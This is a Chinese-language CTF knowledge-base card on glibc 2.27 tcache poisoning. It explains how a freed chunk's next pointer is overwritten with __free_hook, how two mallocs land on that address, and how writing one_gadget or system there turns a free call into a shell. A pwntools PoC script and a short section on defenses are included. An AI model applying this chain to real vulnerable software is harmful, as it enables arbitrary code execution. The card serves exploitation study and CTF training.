---
id: binary-pwn-heap-tcache-poisoning-fd-edit-freehook
title: tcache poisoning：借 UAF/越界写改已释放 tcache 块的 fd 为 __free_hook，两次 malloc 拿到 free_hook 写入 one_gadget/system，free 触发拿 shell
type: scenario
domain: binary
path: binary/pwn/heap
technique: tcache-poisoning-fd-freehook-onegadget
tags:
- pwn
- heap
- tcache
- tcache-poisoning
- glibc-2.27
- free-hook
- one-gadget
- uaf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1361
  verified_at: '2026-12-17T13:20:52+08:00'
  notes: 已对照原文核对：developer 隐藏菜单 scanf(%10s) 写已释放 balance 块 fd、withdraw(1,0x90) free 后 developer(1,p64(__free_hook))、create(0x90) 两次第二次得 free_hook、one_gadget 0x4f322、withdraw(2,0x90) 触发 __free_hook，均与原文 exp 一致；tcache 不检查 size/无需伪造 chunk 的原理描述与原文一致。dedup 唯一 duplicate 为自身，候选均为其他题/其他原语整链，非同链；未验证点：未本地跑 PoC。无受影响版本声明，未设 versions；无竞赛或题目名与来源信息。
url: /docs/binary/pwn/heap/binary-pwn-heap-tcache-poisoning-fd-edit-freehook/
draft: false
kb_aliases:
- tcache poisoning
- tcache posioning
- 改写 tcache fd 任意地址分配
- tcache 投毒 free_hook
- 无 size 检查的 tcache 任意分配
- glibc 2.27 tcache poisoning
---

## 一句话结论

tcache poisoning 与 fastbin attack 类似但限制更少：free 进 tcache 的块不需要伪造 chunk、也不检查目标 size，只要用 UAF 写（或其它能写已释放块的原语）把其 `next`（fd）改成目标地址（如 `__free_hook`），之后连续两次 malloc 就能让第二次分配到该地址，写入 one_gadget 或 system，再 free 一个可控内容/参数触发 `__free_hook` 即拿 shell。

## 原理

- **tcache 单链表结构**：free 进 tcache 的块，其用户区前 8 字节保存 `next` 指针指向同一 bin 的下一个空闲块（glibc 2.26-2.31 为明文指针，无 safe-linking）。malloc 时 `tcache_get` 返回当前表头块并把表头更新为它的 `next`。
- **为什么比 fastbin attack 容易**：fastbin 会对取出的块做 size 校验（需要找 size 字段匹配的伪造位置），而 tcache 直接从链表按记录取块，不检查返回地址处的 size/合法性，也不需要预先在目标处伪造 chunk 结构；只要 fd 指向可写内存，就能“malloc”到任意地址。
- **poisoning 步骤**：① 让一个可控大小的块 free 进 tcache；② 通过 UAF edit / 隐藏写功能 / 溢出等原语改写该块 `next` 为目标地址（如 `__free_hook`）；③ malloc 一次取走该块（表头变为被改写的目标地址）；④ 再 malloc 一次直接返回目标地址；⑤ 向目标地址写入 `system`/one_gadget。
- **原文示例（隐藏的 developer 写功能，10 字节 scanf）**：`withdraw(1,0x90)` 把 0x90 的 wallet 1 的 balance chunk free 进 tcache；`developer(1, p64(__free_hook))` 经 `scanf("%10s", balance_ptr)` 把已释放块的 next 改成 `__free_hook`；`create(0x90)` 两次，第二次返回 `__free_hook`；`developer(3, p64(one_gadget))` 写入 one_gadget；最后 `withdraw(2,0x90)` free 掉 0x90 块 → 调用 `__free_hook(ptr)` → one_gadget 命中拿 shell。
- **为什么能拿 shell**：glibc 2.27 中 `free(ptr)` 会调用全局函数指针 `__free_hook(ptr)`（`__free_hook` 非空时）；改成 one_gadget（如 2.27 的 libc+0x4f322）或改成 `system` 并让被 free 的块内容为 `/bin/sh\0`，即把 free 变成命令执行。
- **缺一不可**：需要能对已释放 tcache 块做写（UAF write / 隐藏写 / 溢出）；libc 基址已知（前面先 unsorted bin 泄露）；glibc < 2.34（有 hook）且无 safe-linking（或已处理编码）。

## 触发条件

- glibc 2.26-2.31（tcache 开启、无 safe-linking）；glibc < 2.34（`__free_hook` 仍存在）。
- 存在把已释放 tcache 块内容改写的能力（UAF edit、隐藏写菜单、越界写等）。
- 已泄露 libc 基址（或目标地址已知）。
- 能触发一次 `free` 调用（任何 free 都会先走 `__free_hook`）。

## 利用步骤

1. 申请并 free 一个大小 ≤0x408 的块，使其进入 tcache（记下其 bin）。
2. 用写原语覆盖该已释放块的 next 指针，写入目标地址（如 `__free_hook`）的 8 字节小端。
3. 连续 malloc 两次同大小块：第一次返回刚 free 的块（并把表头设为目标地址），第二次返回目标地址。
4. 向第二次拿到的“块”（即目标地址）写入 `system` 或 one_gadget。
5. 触发 free：若写的是 one_gadget，free 任一可控指针即可；若写的是 system，需 free 一个内容为 `/bin/sh\0` 的块。
6. 后续交互拿 shell。

## PoC

```python
from pwn import *
p = process('./chall')          # 二进制名用占位
libc = ELF('/lib/x86_64-linux-gnu/libc-2.27.so')
# ...（前置：已有 libc.address，见 tcache 泄 libc 卡）...

# 1) 把 0x90 的块 free 进 tcache
withdraw(1, 0x90)
# 2) 用隐藏写功能（scanf("%10s", balance_ptr)）改写已释放块的 next = __free_hook
developer(1, p64(libc.sym['__free_hook']))
# 3) 两次 create(0x90)：第一次取回原块，第二次分配到 __free_hook
create(0x90)   # 2
create(0x90)   # 3  → 返回 __free_hook
# 4) 向 __free_hook 写 one_gadget（glibc 2.27 one_gadget 偏移 0x4f322）
one_gadget = libc.address + 0x4f322
developer(3, p64(one_gadget))
# 5) free 触发 __free_hook → one_gadget
withdraw(2, 0x90)
p.interactive()
```

## 变体与关联

- **目标变体**：除 `__free_hook` 外还可打 `__malloc_hook`（部分版本需满足附近 size 校验/套 `realloc_hook` 调栈）或 GOT/函数表；`system + "/bin/sh"` 与 one_gadget 二选一。
- **原语变体**：写已释放块 fd 的原语可以是 UAF edit、越界写、隐藏写菜单、或 off-by-null 制造的重叠块写（见 [[binary-pwn-heap-glibc231-offby-null-no-uaf-overlap-tcache-freehook]]）。
- **前置泄露**：见 [[binary-pwn-heap-tcache-libc-leak-unsorted-bin-fill-seven]]（>0x408 或填满 7 块进 unsorted bin）。
- **同族**：不想找 UAF 写时可用 double free 制造重复分配，见 [[binary-pwn-heap-tcache-dup-double-free-freehook-system]]；同思路的赛题场景有 [[binary-pwn-heap-copy-paste-single-side-inuse-uaf-tcache-poison-freehook]]、[[ctf-pwn-menu-uaf-heap-overflow-tcache-poison-freehook-system]]。
- **版本边界**：glibc 2.29+ 的 tcache 加入 key 检测/2.32+ safe-linking 需编码 fd；2.34 起 hook 移除，需换 FSOP/exit_funcs 等目标。

## 检测与防御

- 属离线堆题利用，无服务端检测面；防御/出题加固：开启 canary/PIE 不影响本链，关键是删除 `__free_hook`（glibc ≥2.34）、启用 safe-linking（≥2.32）与 tcache key（≥2.29）；程序侧 free 后清空指针、校验写长度以杜绝 UAF 写。
- 分析侧：识别“有 UAF show + 有可写已释放块的功能（隐藏菜单/未校验长度的 edit）”即具备 tcache poisoning 条件，优先找 free 即触发的 hook（`__free_hook`）。
